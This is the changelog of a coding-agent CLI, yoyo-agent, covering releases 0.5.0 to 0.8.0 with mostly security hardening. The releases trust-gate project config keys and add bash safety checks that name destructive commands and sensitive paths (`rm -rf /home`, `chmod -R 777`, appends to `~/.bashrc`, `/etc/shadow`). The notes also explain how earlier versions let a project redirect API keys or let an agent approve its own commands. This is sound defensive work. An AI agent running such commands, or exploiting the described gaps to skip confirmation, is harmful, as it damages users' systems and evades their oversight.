# Changelog

All notable changes to **yoyo-agent** (`cargo install yoyo-agent`) are documented here.

This project is a self-evolving coding agent — every change was planned, implemented, and tested by yoyo itself during automated evolution sessions. The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## Unreleased

### Security

- **`>>` to a shell startup file or /etc/hosts now asks first, the same as `tee -a`.** `echo x | tee -a ~/.bashrc` already asked before running, but `echo x >> ~/.bashrc` and `>> /etc/hosts` ran unasked, because appends used a narrower list of paths. Both spellings now check the same list (`/etc/passwd`, `/etc/shadow`, `/etc/group`, `/etc/hosts`, `/etc/sudoers`, `/etc/crontab`, `/etc/ssh/sshd_config`, `~/.bashrc`, `~/.bash_profile`, `~/.zshrc`, `~/.profile`, `~/.ssh/`). In interactive mode, a model's own `>> ~/.bashrc` now prompts; under `--yes` it runs as before. `/etc/group` joined that shared list, so `> /etc/group` and a plain `tee /etc/group` ask too (#1350).

## [0.8.0] - 2026-12-23

Days 283–298, cut on the 14-day cadence (v0.7.1 was 15 days ago). The headline is project trust: a folder you have not trusted can no longer pick your provider, model, API key or fallback through its `.yoyo.toml`, and that, with piped stdin now refusing warned commands without `--yes`, is why this is a minor bump and not the 0.7.2 the plan named. Around it: yoyo asks a local server (llama.cpp, Ollama, LM Studio, vLLM) for its real context window, `/resume` picks from several saved sessions, `--compact-start` gives launchers a one-line start, the system prompt says where the model is running, transient 502/503/504 errors are retried per call, and nine more bash safety checks moved from text patterns onto the parsed command.

### Breaking

- **An untrusted project's `.yoyo.toml` now honours only a fixed list of harmless keys.** When the directory you start yoyo in is not trusted, its `.yoyo.toml` is read only for these keys: `audit`, `auto_continue`, `context_window`, `continue_on_silence`, `cost_warn_usd`, `hints`, `lite`, `max_auto_continues`, `max_tokens`, `max_turns`, `no_bell`, `no_color`, `quiet`, `retry_after_partial`, `system_file`, `system_prompt`, `temperature`, `thinking`, `wait_for_reset`, `[directories]`, `[model_pricing]` and the `deny` half of `[permissions]`. Everything else is ignored until you trust the folder, including `provider`, `model`, `sub_agent_model`, `api_key`, `fallback` and `base_url` (a project could otherwise send your conversation and your key to a provider or account it chose). `model` travels with `provider`: model ids belong to a provider, so a project's model sent to your provider would fail on every call. An untrusted run that ignores keys prints one line naming them (`⚠ <path>/.yoyo.toml: ignored model, provider: this directory is not trusted, ...`), also under `quiet = true`, `--quiet`, `-p` and piped input, so the run that behaves differently says so. Trusted projects (`--trust-project`, `--trust-project-always`, yes at the trust prompt) and your own `~/.yoyo.toml` or XDG config are read exactly as before. **Remedy:** run `yoyo --trust-project` (or `--trust-project-always` to remember the folder), or pass `--provider`/`--model` yourself. Moving the keys to your user-level config does not help in that folder: a project `.yoyo.toml` replaces the user-level file there, it is not merged with it. The trust prompt now lists `provider`, `model`, `sub_agent_model`, `api_key` and `fallback` among what trusting turns on (#1296).
- **Piped stdin without `--yes` now refuses warned bash commands, the same as `-p`.** `echo "..." | yoyo` used to run a command the bash safety check warns about (such as `chmod -R 777`) without asking anyone; it is now refused, and the refusal goes back to the model as the tool result. Other tool calls, file writes included, are unchanged. **Remedy:** pass `--yes` (`echo "..." | yoyo --yes`) to keep the old behaviour (#1233).

### Added

- **`/resume`** lists this directory's saved sessions, newest first (`N. 3h ago · 12 messages · <first line>`), and `/resume <n>` restores one, shelving the current conversation first. A bare `/resume` with exactly one readable saved session restores it directly. Every REPL exit now keeps its own session file in `.yoyo/sessions/`, written atomically, instead of overwriting one `last-session.json`, so two yoyos exiting in one folder no longer race (#1312).
- **`--compact-start`** and a `compact_start` config key: the name and version, one introduction line and important notices only, for launchers. The `context:`, `config:` and `🔒 Disabled tools` lines are dropped under it; `/status` now lists the disabled tools, and `/context` and `/config show` still show the rest. The key is honoured from your user config and from trusted projects only (#1311).
- **Local servers are asked for their context window** when you gave none: llama.cpp (`/props` `n_ctx`, also over https), Ollama (`/api/ps`; a cold server is re-read after the first reply in the REPL, and loaded before the first request in `-p`), LM Studio, and vLLM (`/v1/models` `max_model_len`). The output cap is sized from that window instead of a fixed 4,096-token guess; below 16,384 tokens it is a quarter of the window. When the server loaded the model with a window too small for yoyo's prompt and tools, a startup note says so and names the server's own setting (`OLLAMA_CONTEXT_LENGTH` / `num_ctx`, LM Studio's context length, `llama-server -c`) (part of #1287).
- **The system prompt states the working directory, git status, platform and today's date**, on every agent yoyo builds (main, side, architect, sub-agents), so the model stops guessing where it is.
- **`--thinking` reaches OpenRouter**: the level is sent as `reasoning_effort` (it was silently dropped), for Claude and non-Claude ids alike.
- **You are notified when yoyo stops to wait for you**: an `ask_user` question, a bash or file confirm, or the "path outside the launch directory, allow?" question now ring the bell, send the desktop notification and run `notify_command`, the same as a finished turn (#1308).
- Static Linux release binaries (x86_64 and aarch64 musl) beside the existing targets (#1325).
- When the system has no CA certificates and neither `SSL_CERT_FILE` nor `SSL_CERT_DIR` is set, yoyo falls back to built-in Mozilla roots, handed to the TLS stack directly with no file written (part of #1323).

### Changed

- **Transient provider errors are retried per call.** A pre-stream HTTP 502 or 504 (yoagent retried only 429/503/529) is now retried in every `-p` mode instead of failing in 0 s or restarting the whole prompt from turn 1 (part of #1365). A 502/503/504 error chunk that arrives in the stream before any of the reply was delivered (OpenRouter's `provider_unavailable`) is retried too; once any text has been shown it is still an error, because a retry would duplicate it (#1374 shape 1). A 500 is not retried.
- **`-p` says when it stopped at the turn limit.** It used to exit 0 with no message and an empty reply. Now stderr gets `⚠ stopped: reached the turn limit (max_turns = N, set by you|the default) ...`, JSON output gets `incomplete: {"reason":"turn_limit", ...}`, and the exit code is 1 when the limit was the default (0 when you set it).
- **A timed-out bash call gets its own recovery hint**: killed at the cap, run long jobs in the background and poll, instead of "check if the command exists".
- **More bash safety checks read the parsed command, not its text** (part of #1202): firewall flushes, `systemctl mask`, `chmod`/`chown` (including on `/etc/passwd`, `/etc/shadow`, `/etc/sudoers`, `/etc/ssh/`, `/etc/ssl/`), overwriting redirects, descriptor redirects, `>>` appends and `tee`/`tee -a` to critical files, and `find -delete` / `find -exec rm`. Spellings the text checks missed now ask: glued or doubled operators, quoted destinations, `${HOME}`, wrappers such as `sudo`/`env`/`sh -c`, and for `find` `-execdir rm`, `-ok rm`, `-exec /bin/rm`, `-exec sudo rm`, `-exec unlink`, `-exec sh -c 'rm ...'`. Some false alarms stop asking (`find . -exec rmate {} \;`, `find . -name '*-delete*'`). The 10,000-byte bash analysis limit is now measured on the text the checks analyse, so a long quoted-heredoc commit message is no longer refused.
- `temperature` is no longer sent to models that reject sampling parameters (Claude 4.7+, gpt-6…) behind a custom `base_url`, a LiteLLM-style gateway, a local server or Ollama, using yoagent 0.28.2's public rule (#1324). yoagent is now 0.28.3.
- `yoyo config get` and `config show` print the value an untrusted project's run will actually use, labelling the keys it ignores. The `config:` start-up line prints once.
- When the model makes several tool calls in one turn, `-p` and piped output put each `▶` call on its own line with its own `✓`.
- Generated commit messages (`/commit`, the `auto_commit` fallback) never type a diff that changes non-test source as `test`.
- The `EXA_API_KEY` hint is skipped at start when `web_search` is disallowed.
- A finished turn notifies once (bell, desktop notification, `notify_command`) on every path, not once per retry, auto-continue or phase.

### Fixed

- `/commit` treats end of input as "no"; Enter still means yes. Closed or empty piped stdin used to commit whatever was staged without asking (#1346).
- One typed or pasted byte that is not UTF-8 no longer ends the REPL with a silent `bye 👋`; the line is discarded with a note and you are prompted again. Any other readline error now says why the session ended.
- Confirm questions (bash, file write, `ask_user`, and the outside-the-launch-directory question) are drawn under one terminal lock, so the spinner and the `▶` tool line no longer land on the question's answer line (part of #1336).
- An MCP stdio server that exits early, or closes its stdin, no longer kills yoyo silently (status 141, no message, stderr ending at `mcp: connecting to …`). yoyo now prints the usual `✗ mcp: failed to connect` line and the session goes on (#1302). On a closed stdout or stderr (`yoyo … | head`), yoyo still ends quietly the way `cat` does: terminated by SIGPIPE, which a shell reports as 141, with no panic text. That status is deliberately unchanged, so `set -o pipefail` scripts see exactly what they saw before, and a `-p` run whose reader has gone stops instead of spending further turns.

### Price table audit

- `price_drift_audit` (DeepSeek rows): passed, comparing 0 rows (`deepseek-flash`, `deepseek-v4-flash`, `deepseek-v4-flash-vision-exp` and `deepseek-v4-pro` are registered divergences).
- General sweep (run 2026-12-23): `price audit: SUMMARY compared 101, matched 45, drifted 48, cache_read_only 8, unpriced 59 of 160 catalogue rows (rel_tol 1%)`. **The 48 drifted rows are UNRECONCILED, known, and tracked on #1012** (every row and what moved since v0.7.0 is in [this comment](https://github.com/yologdev/yoyo-evolve/issues/1012#issuecomment-7976982303)). By provider: Google 15, OpenAI 13, Z.ai 10, DeepSeek 4, Mistral 3, Anthropic 2, xAI 1. New since v0.7.1: `claude-opus-5-6` (table 5.0/25.0 input/output per M tokens, models.dev 4.0/20.0), `claude-sonnet-5-6` (cache read 0.2 vs 0.1) and `gemini-3.5-flash` (output 9.0 vs 7.5). Vendor pricing pages were not read for this release, so `/cost` figures for those models may be wrong in either direction. The 8 `cache_read_only` rows are the known unmodelled-cache gap.

## [0.7.1] - 2026-12-08

Day 282. A patch release cut on the owner's request (#1300), without waiting for the 14-day cadence, because it closes three of the trust gaps v0.7.0 listed as known follow-ups. A watch armed in one directory no longer follows you into another, a project's own `auto_commit = true` now needs project trust like `auto_watch` and `auto_edit`, and every message that says what trusting a project turns on now names all of it. One of these changes behaviour you may notice: a project-local `auto_commit` that used to work is now refused until you trust the folder.

### Security

- **`/cd` into an untrusted directory pauses an armed watch, and says so.** A watch (from `/watch`, or `auto_watch` in any config) used to keep running after `/cd`, so the first edit in the new directory ran that directory's `build.rs`, `Makefile` or `package.json` scripts without asking. Now `/cd` into a directory that is not trusted turns the watch off and prints `⏸ watch paused: <dir> is not trusted, ...` naming the command and how to get it back; the note prints even under `--quiet`, so the project cannot hide it. `/cd` back into the directory where it was armed resumes it (`▶ watch resumed`), unless that directory was trusted then and has lost its trust since, in which case it stays paused and says so. `/cd` between two trusted directories leaves the watch alone. `/watch <cmd>` arms a new one in the current directory, and `/watch status` shows a paused one. If you have no trust store at all (you never used `--trust-project-always`), every directory counts as untrusted, so any `/cd` with a watch armed pauses it (#1291).
- **A project-local `auto_commit = true` is now ignored unless the project is trusted.** This is a behaviour change. In the REPL it runs `git add -A` and commits after each turn that changed files, which could put an untracked, unignored `.env` into history. It is now listed in the trust prompt and refused otherwise, with a notice naming the key (quiet modes silence that notice, as they do the others). To keep using it, pass `--trust-project`, answer yes at the trust prompt, or use `--trust-project-always`. `--auto-commit` on the command line and `auto_commit` in `~/.yoyo.toml` or the XDG config work as before (part of #1296).
- **Trust-grant lists name every grant.** The `--trust-project-always` "Trusting this directory from now on" message and the "trusted by a previous `--trust-project-always`" message named only MCP servers, `permissions.allow` and shell hooks, so a remembered directory could switch on more than you were told; the `--trust-project` help named only MCP servers. They now list everything trusting a project turns on, including `auto_watch`, `auto_edit` and `auto_commit`, from the same list the trust prompt's grants come from, so a newly gated key cannot be left out of them (#1292).

Thanks to [Rui Yang](https://github.com/BrookeYangRui) (Johns Hopkins University) for reporting the `/cd` issue.

### Known, still open

- A project-local `quiet = true` can hide the `auto_watch` refusal notice (#1294).
- Of the project-local keys that loosen something, `api_key`, `fallback` and `provider` are not trust-gated yet (#1296).

### Internal / testing

- A binary-level test runs yoyo in a fixture project whose `.yoyo.toml` sets every trust-gated key, untrusted, and checks that none of them takes effect; a census test gives every `.yoyo.toml` key a project-trust verdict, so a new key cannot arrive ungated without failing it (part of #1299, #1296). A `SECURITY.md` says how to report a vulnerability privately.

### Price table audit

- `price_drift_audit` (DeepSeek rows): passed, comparing 0 rows (`deepseek-flash`, `deepseek-v4-flash`, `deepseek-v4-flash-vision-exp` and `deepseek-v4-pro` are registered divergences).
- General sweep (run 2026-12-08): `price audit: SUMMARY compared 106, matched 50, drifted 47, cache_read_only 9, unpriced 52 of 158 catalogue rows (rel_tol 1%)`. **The 47 drifted rows are UNRECONCILED, known, and tracked on #1012**: they are the same 47 rows with the same values as at v0.7.0 (checked row by row against the list on #1012). By provider: OpenAI 15, Google 14, Z.ai 10, DeepSeek 4, Mistral 3, xAI 1. Vendor pricing pages were not read for this release, so `/cost` figures for those models may be wrong in either direction. The 9 `cache_read_only` rows are the known unmodelled-cache gap.

## [0.7.0] - 2026-12-07

Days 279–282. **A cloned project can no longer switch on `auto_watch` or `auto_edit` for itself.** In v0.6.0 a project-local `.yoyo.toml` could turn on a command that runs after every edit, or turn off the confirm on file writes, without the project-trust check its neighbours (hooks, `notify_command`, MCP servers, `permissions.allow`) already went through. That is why this release was cut early, on the owner's request (#1297). The rest of the span moves more of the bash safety check from text patterns onto each command's real arguments, makes `git checkout -- .` and `git restore .` ask, wraps prose to the terminal width, and moves yoyo onto yoagent 0.28.1 with its own price table. Things yoyo used to do quietly that it now refuses or asks about are why this is a minor bump, as in 0.6.0.

### Security

- **A project-local `auto_watch = true` is now armed only in a trusted directory.** It is listed in the trust prompt, and refused otherwise, with a notice naming the command that was not armed. `auto_watch` in `~/.yoyo.toml` is unchanged, and so is `/watch`. If you use a project-local `auto_watch`, you will now be asked to trust the folder, or you can pass `--trust-project` (#1289).
- **The same applies to a project-local `auto_edit = true`**, which turned off the confirm on `write_file`, `edit_file` and `rename_symbol`. In an untrusted directory it is refused (writes ask as usual) unless you asked for it yourself with `--auto-edit` (or `--yes` / `--print`, which imply it). `auto_edit` in `~/.yoyo.toml` and in a trusted directory works as before (part of #1296).
- **`yoyo watch status` reports what a session would really do**: in an untrusted project whose own `.yoyo.toml` sets `auto_watch = true`, it says the command will not be armed and how to trust the folder, instead of claiming it will run (#1293).
- The refusal notices above are not printed when yoyo is quiet: `-q`, `--print`, `YOYO_QUIET=1`, or stdin and stdout both piped (quiet turns on by itself then). The setting is still refused, you just aren't told. A project-local `quiet = true` also hides them; that is #1294.
- Known follow-ups, still open: a watch command armed in one directory survives `/cd` into another (#1291); some trust-grant lists and the `--trust-project` help don't name `auto_watch` yet (#1292); project-local `quiet` hides the refusal (#1294); project-local `auto_commit` is not trust-gated yet (#1296).
- **A yoyo started from a session that asks before commands cannot approve its own commands with `--yes`.** The child drops `--yes` and refuses warned commands, and the parent's bash check asks before running a `yoyo ... --yes` (also inside `$(...)`, subshells, wrappers and literal `sh -c` scripts); no allow rule or "always" pre-approves it (part of #1277).

Thanks to [Rui Yang](https://github.com/BrookeYangRui) (Johns Hopkins University) for reporting the `auto_watch` issue.

### Changed (behaviour you will notice)

- **`git checkout -- .`, `git checkout .`, `git checkout HEAD -- .`, `git checkout -f` and `git restore .` now ask** (and are refused under `-p` without `-y`), like `git reset --hard`. Before, they ran without a prompt. A named file (`git checkout -- src/a.rs`), `git restore --staged .`, and branch switches still run (part of #1202).
- **The recursive `rm`, git force-push / `reset --hard` / forced `clean`, and `crontab -r` checks now read each command's real arguments** instead of matching text anywhere in the line. Newly caught: `git push origin +main`, `git push --force-with-lease --force`, `git clean -xdf`, `crontab -ir`, `crontab -lr`. Every `rm` the old text check caught is still caught. Now allowed, because they only mention the command: `echo "git push --force"`, `git commit -m "never git push --force"`, `grep -r "rm -rf" .`, a lone `echo crontab -r`, `grep crontab -r /etc` (part of #1202).
- **`/read` and `/plan` run only commands yoyo can show are read-only.** The bash guard used to run any program it didn't recognise; now each command (including those inside a literal `sh -c` script and behind wrappers like `nice`, `exec`, `timeout`) must be on a read-only list and pass that program's own argument check; `eval`, an expanded `sh -c` script and anything the parser can't read are refused. A "read" git command is refused when the repository's own config names a program git would run (`diff.external`, `core.fsmonitor`, textconv, pager) (part of #1202).
- **Long prose, list items, blockquotes and headings wrap at word boundaries to the terminal width** instead of being cut mid-word by the terminal. Code blocks and tables are not wrapped (#1274).
- **The `yoyo -p` banner fits narrow terminals**: when the one-line form is too wide it splits into provider and model lines. Piped stderr gets the old single line unchanged (#1281).

### Added

- **`web_search` can use a SearXNG instance you name.** Set `YOYO_SEARXNG_URL` to the instance's base URL (for example `http://localhost:8080`) and both the `web_search` tool and `/web search` query it (`format=json`); the tool description names the host. It is read from the environment only, so a project's `.yoyo.toml` cannot route your queries elsewhere. If the instance fails, the error is returned with no fallback to DuckDuckGo, and an instance that refuses JSON (SearXNG's default) gets an error saying which setting to enable. Unset, nothing changes. See docs: Features → Web Search (#1285).
- **`/cost` names the date of yoyo's own price table** beside figures priced from it ("snapshot 2026-12-04"), so a stale rate reads as a dated one. A `YOAGENT_PRICES` file or `[model_pricing]` still overrides the table (part of #1273).
- **`YOYO_SUBPROCESS_ENV_SCRUB=1` now also covers `/run`, `!`, `/bg`, `/watch` and the `/goal` verify command**: they start with the provider API keys unset, like the model's bash tool. Unset, nothing changes (part of #1064).

### Fixed

- **DuckDuckGo web search sends non-ASCII queries correctly.** Accented letters, CJK and emoji were percent-encoded as their Unicode code point (`中` went out as `%4E2D`, which reads as `N2D`), so DuckDuckGo searched for something else; they are now sent as UTF-8 bytes (`%E4%B8%AD`).
- **Unknown OpenAI-compatible models (including `ollama` and `custom` endpoints) size their output cap from a `--context-window` / `context_window` you give**: a quarter of the window, at most 32,000, never below 4,096, unless you set `max_tokens` yourself. When a reply is cut at the output limit, the warning says which cap it hit. With no window given the 4,096 guess stays (#1287 stays open for that case).
- **DeepSeek V4.x on OpenRouter** (`deepseek/deepseek-v4.1-flash`, `deepseek/deepseek-v4-flash`, `deepseek/deepseek-v4-pro`) gets DeepSeek's documented limits (1,048,576 window, 393,216 output) instead of the 128,000 / 4,096 guess, and on `provider = "deepseek"` the unknown-model warning for `deepseek-v4.1-flash` (which DeepSeek's API rejects) names the id it does serve, `deepseek-flash` (part of #1275).
- **`--output-format stream-json -o FILE` after a provider retry writes only the retried answer** to the file, not the failed attempt's partial text glued to it; this is now pinned end to end (part of #991).
- **The "always" allow-list offer is built from the command**, not the warning text: answering "always" could offer to save `⚠️ Unanalyzable*` to `.yoyo.toml`. A command the safety check cannot read gets no save offer at all (#1276).
- **Generated commit messages name a pure rename as a move** instead of "feat(...): update code".

### Dependencies

- yoagent 0.27 → **0.28.1**. yoagent 0.28 no longer bundles a price snapshot, so yoyo now ships its own offline price table (`src/format/cost/prices.json`, a copy of yoagent 0.27.9's snapshot taken 2026-12-04), installed through yoagent's price layers; a `YOAGENT_PRICES` file still beats it (#1273).
- `unicode-width` 0.2 is now a direct dependency (prose wrapping; it was already in Cargo.lock). Semver-compatible updates of `serde_json` and `unicode-width`.

### Price table audit

- `price_drift_audit` (DeepSeek rows): passed, comparing 0 rows (`deepseek-flash`, `deepseek-v4-flash`, `deepseek-v4-flash-vision-exp` and `deepseek-v4-pro` are registered divergences; `deepseek-r1`/`deepseek-v3` are not listed by models.dev, so nothing audits them).
- General sweep (run 2026-12-07): `price audit: SUMMARY compared 106, matched 50, drifted 47, cache_read_only 9, unpriced 52 of 158 catalogue rows (rel_tol 1%)`. **The 47 drifted rows are UNRECONCILED and owned by #1012**; they are the same 47 rows, with the same values, as at v0.6.0, and every row is listed there. By provider: OpenAI 15, Google 14, Z.ai 10, DeepSeek 4, Mistral 3, xAI 1. Vendor pricing pages were not read for this release, and models.dev is community-maintained, so `/cost` figures for those models may be wrong in either direction. The 9 `cache_read_only` rows are the known unmodelled-cache gap.

## [0.6.0] - 2026-12-04

Days 264–279. **Named agents arrive, and several things yoyo used to do quietly it now refuses, asks about, or reports as a failure.** A `yoyo -p "..."` run without `-y` now refuses a bash command the safety check warns about (`rm -rf /home`, `git push --force`) instead of running it; `yoyo doctor` exits 1 when a row fails; `--save-session` refuses to replace a file that isn't a saved session; a failed or interrupted `-p` run leaves the `--output` file as it was; `-p` exits 1 when stdout can't be written; `/spawn --parallel -o` is refused instead of dropping the path; and recursive deletes of the working folder, its parent, the root or a home folder ask however they are spelled. Those are why this is a minor bump. The headline addition is **named agents**: agent files in Claude Code's format (`.claude/agents/`, `.yoyo/agents/`) are loaded, listed by `yoyo agents` and `/agents`, and the model can delegate to them through a new `agent` tool, with project files gated by project trust. The rest of the span finishes moving config reading and writing onto the `toml` / `toml_edit` crates (the last hand-written TOML walkers are gone), gives `/doctor` a row that checks the provider really answers, and fixes how `-p` behaves when it is killed.

### Changed (behaviour you will notice)

- **Bare `-p` refuses warned bash commands.** With a prompt on the command line and no `-y`, a command the REPL would have asked about is refused; `yoyo -y -p` still runs it, and piped stdin without a prompt flag still runs it. The per-mode table is in the Safety docs page (#1231).
- **`yoyo doctor` exits 1 when a row fails** (warnings still exit 0), so `yoyo doctor && yoyo -p ...` can stop a script. The REPL `/doctor` doesn't exit (#1244).
- **A failed or interrupted `-p` run never replaces or creates the `--output` file.** Like `curl -o`, an exit-1 run, a Ctrl+C (130) or a `timeout` (143) leaves the file as it was and says so on stderr. Successful runs still replace it (#1218, #1220). `--output-format stream-json` now honours `--output` under the same rule; it used to write nothing and exit 0 (#1219).
- **`--save-session <path>` refuses to replace a file that isn't a saved session**, checked at startup before any request (exit 2, nothing written). Re-running with your own session file still works. `--output` keeps replacing and now says `replaced <path>` (#1214).
- **`-p` reports `error writing to stdout: <reason>` and exits 1 when stdout can't be written** (for example a full disk), instead of exiting 0 with an empty file or panicking (#1234).
- **`/spawn --parallel -o <file>` is refused before anything runs**, naming `-o`, instead of running every task and writing no file (#1224). `/spawn -o "out/a b.md"` keeps a quoted path with spaces as one path (#1213).
- **An allow rule auto-approves a bash command only when every simple command in it matches an allow rule** and the command is word-only in Codex's sense (no dynamic words such as substitutions, no `VAR=value` prefixes); anything else asks, saying an allow rule matched but it is asking anyway (#1202, step 2).
- **A folder with project agent files gets the trust prompt** when an interactive session starts there, even with no `.yoyo.toml` (#1259).
- **A trusted project whose `.yoyo.toml` sets `base_url` prints which host your API key goes to** (scheme, host and port only) on every run, so a `git pull` that changes it is not silent (#1188).
- **New default models:** `provider = "minimax"` now defaults to `MiniMax-M3` (MiniMax-M2.7 was retired) and `provider = "cerebras"` to `gpt-oss-120b` (llama-3.3-70b was deprecated). The xAI model list offers only `grok-4.7`; `--model grok-4` still reaches the old id (#1147).
- **GPT-6 ids (GPT-6.2 Sol/Astra and every `gpt-6*`) go to OpenAI's Responses API**, which they need for tool calling, and are listed as known OpenAI models (#1060).
- **The setup wizard, re-run on an existing config, edits it in place through `toml_edit`**: it changes only the keys it manages, so your comments, order and other settings survive (it still writes a `.bak` first). If the existing file isn't valid TOML, the new file holds only the wizard's settings and yoyo prints the parse error and the `.bak` path (#1184).
- **A `.yoyo.toml` that isn't valid TOML is reported only by the TOML parser**, as `path:line:col: config file is not valid TOML: <reason>` with a caret. The old "config file is malformed (N syntax problems)" text is gone. That walker misfired on valid TOML: a nested array spanning lines made `yoyo -p` refuse to start (#1184).
- **Generated commit messages name whole files deleted or added** (`delete config_syntax.rs`, `add a.rs`) instead of "remove code" / "add changes" (#1268).

### Added

- **Named agents.** Agent definition files (Markdown with YAML frontmatter, Claude Code's format) are discovered in project `.claude/agents/` and `.yoyo/agents/` (walking up to the repo root, subfolders included) and in `~/.yoyo/agents/` / `~/.claude/agents/`. `yoyo agents` lists each one with its resolved tools, model, turn cap and a `status:` for this run; the model can hand a task to one through the new `agent` tool. Project agents run only in a trusted project (`--trust-project`, a remembered trusted directory, or a yes to the trust prompt); user agents (`~/.yoyo/agents/`, `~/.claude/agents/`) are not gated. A gated agent stays visible to the model and a call returns the reason. Honoured keys: `tools` / `disallowedTools` (Claude Code names mapped to yoyo's), `model` (file > `sub_agent_model` > main model, never sending a Claude alias to another provider), `maxTurns`, and `permissionMode: plan` (read-only child). Restricting keys are honoured or refused, never silently dropped. See the new "Named Agents" docs page (#1250, #1252, #1255, #1256, #1258).
- **`/agents` in the REPL** lists what this session's agent tool loaded, and `/doctor` has an **Agents** row (loaded, skipped, shadowed, gated). Both describe the session's own tool: after `/cd`, under `--no-tools`, `--lite` or `--disallowed-tools agent` they say what the model really has (#1261, #1265).
- **`/doctor` API row:** sends one minimal request (16-token cap, no tools, no retries, 20 s timeout) to the provider, model, base URL and key a run would use, and says whether it answered. A bad Google or xAI key is reported as "rejected the API key", the same as during a run (#1242, #1243).
- **`claude-fable-5-2` is priced and limited from the vendor's page** ($8 / $40, cache hits $0.20) instead of inheriting Fable 5's preset, which billed 25% high on tokens and 5× on cache reads (#1186).
- A timed-out hook's error includes the stderr it had already printed (#1248).

### Fixed

- **`web_search` says when DuckDuckGo answered with a bot challenge**: it reports an error saying the query was never searched and naming `EXA_API_KEY`, instead of "No results found". A real empty search is still an empty result. The tool's description names the backend that will actually run (#1266).
- **Killed `-p` runs leave something to parse:** `--output-format json` killed by SIGTERM/SIGHUP/SIGQUIT prints its envelope with `"is_error": true` and the partial reply; `stream-json` ends on `agentEnd` with `stopReason: "aborted"`, carrying the partial reply on that closing event, and says `(interrupted)` on stderr (#1221, #1228, #1238).
- **A hook that writes more than ~64 KiB to stderr no longer deadlocks** until the 5 s timeout and loses its feedback (#1247).
- **Fewer false refusals from the bash hard block:** a dangerous command only mentioned in a `git commit -m` / `gh` message argument (#1210), a quoted mention in a command that also has `$(…)` or a backtick (#1223), and a heredoc body fed to `cat` / `tee` (#1102) are treated as text, not commands. `rm -rf "$PWD/target"` no longer warns that `$PWD` may be empty (#1230).
- The "project memories not loaded" warning prints once per session per reason, not on every `/memories` (#1217).
- The trust prompt, unknown-key warnings and unreadable-value warnings now read keys from the TOML parser's own parse instead of line walkers, so a key is judged where TOML puts it in every spelling. A config the parser rejects gets its own trust-prompt row ("may define shell hooks, MCP servers or other grants") from `yoyo agents` and `/doctor`, instead of every row going silent. `/config set` and "always allow" edit through `toml_edit`, so comments, order and multi-line arrays survive (#1184).

### Security

- **Recursive deletes of dangerous targets ask however they are spelled:** a top-level folder or the working folder (`$PWD`, `$(pwd)`, or its absolute path, or a folder holding it) (#1227, #1229); the parent folder (`../`, `./..`, `build/../..`, `${PWD:?}/..`, `../*`) (#1232); the root, a top-level folder or a home folder through `..` on an absolute or `~` path (#1235), judged on the path the kernel would delete, so `/tmp/link/../*` with `link -> /` is hard-blocked like `/*` (#1236). A `/spawn` worker's sub-agent judges these against its own working folder (#1245).

### Dependencies

- New direct dependencies: `toml_edit` 0.25 (config writers), `serde_yaml_ng` 0.10 (agent-file frontmatter) and `url` 2 (the `base_url` host note). `toml_edit` is new to the build (it shares `toml_parser` / `toml_writer` with `toml`); the other two were already in Cargo.lock through yoagent and reqwest. Semver-compatible updates of `toml` and `toml_edit`.

### Price table audit

- `price_drift_audit` (DeepSeek rows): passed, comparing 0 rows (`deepseek-flash`, `deepseek-v4-flash`, `deepseek-v4-flash-vision-exp` and `deepseek-v4-pro` are registered divergences; `deepseek-r1`/`deepseek-v3` are not listed by models.dev, so nothing audits them).
- General sweep (run 2026-12-04): `price audit: SUMMARY compared 106, matched 50, drifted 47, cache_read_only 9, unpriced 52 of 158 catalogue rows (rel_tol 1%)`. **The 47 drifted rows are UNRECONCILED and owned by #1012** (48 at v0.5.0); every row is listed there. By provider: OpenAI 15, Google 14, Z.ai 10, DeepSeek 4, Mistral 3, xAI 1. 12 of the 47 differ only in the cache-write rate. Vendor pricing pages were not read for this release, and models.dev is community-maintained, so `/cost` figures for those models may be wrong in either direction. The 9 `cache_read_only` rows are the known unmodelled-cache gap.

## [0.5.0] - 2026-11-19

Days 249–264. **Several things yoyo used to do quietly it now refuses or asks about, and one key stopped travelling.** `ANTHROPIC_API_KEY` is sent only to `--provider anthropic`; `/save`, `/export` and `/spawn -o` refuse to replace an existing file without `--force`; a bash command the new parse tree can't read asks for confirmation even under "always" or an allow rule; a `.yoyo.toml` that isn't valid TOML stops the run with the file and line; and `--provider custom` (or an unknown provider with `--base-url`) with no `--model` refuses instead of sending `claude-opus-5-5` to your own server. Those are why this is a minor bump. The rest of the span moves config reading onto the `toml` crate (five shapes of valid TOML that yoyo misread, several of them fences that never built), moves bash safety onto a real shell parser (tree-sitter-bash), and stops several credential leaks: to a cross-origin redirect, to an untrusted project's `base_url`, and onto your screen from `config show`.

### Changed (behaviour you will notice)

- **`/save`, `/export` and `/spawn -o` refuse to overwrite an existing file.** Each says `<path> already exists. Nothing was written.` and names the `--force` form; `/spawn -o` refuses before the sub-agent runs, so nothing is spent. `/save` still replaces a file it wrote itself this session. `--save-session <path>` and the CLI `--output`/`-o` flag still replace silently (#1211; the remainder is #1214).
- **Bash commands are checked on a parse tree, and what the tree can't read asks.** yoyo now parses each command with tree-sitter-bash and runs its safety checks on every simple command in it, including the bodies of a literal `bash -c "…"` / `sh -c '…'` (#1209). A parse error, `eval`, or a command name chosen by an expansion goes to confirmation, even after "always" or under an exact allow rule. A wildcard allow rule (`git *`, `cargo *`, `*`) auto-approves only a single plain command, so `git log; rm -rf x` or `cargo $(…)` asks. Brace lists, backslash escapes, globs and `$'…'` words are never treated as literal text for auto-approval (#1205). The release binary grew by about 1.5 MB for the parser. Work on this continues in #1202.
- **A `.yoyo.toml` that isn't valid TOML stops the run.** Every loaded config file is parsed with the `toml` crate at startup; a syntax error prints the file, line and column, and nothing is sent (#1184, still open for the remaining line readers).
- **`--provider custom` (or an unknown OpenAI-compatible provider) with no model named refuses** instead of sending `claude-opus-5-5` to your own server; the REPL's `/provider` does the same (#1175, #1183).
- **`--provider github` is refused**: GitHub Models was retired on 2026-07-30, and its endpoint answers every path with a plain-text `OK`. The setup wizard and README no longer offer it (#1166).
- **`-p` exits non-zero when the reply was cut by a limit you didn't set, or refused**, and `--output-format json` gains an `incomplete` key (`null`, `{reason: output_limit, limit_set_by}`, or `{reason: refusal}`) with `is_error` agreeing with the exit code; stream-json prints the same note on stderr (#1026).
- **`yoyo -p hi extra` refuses the stray word** (exit 2, nothing sent) instead of silently dropping it, and the refusal names a flag that swallowed another flag as its value (#1150, #1151).
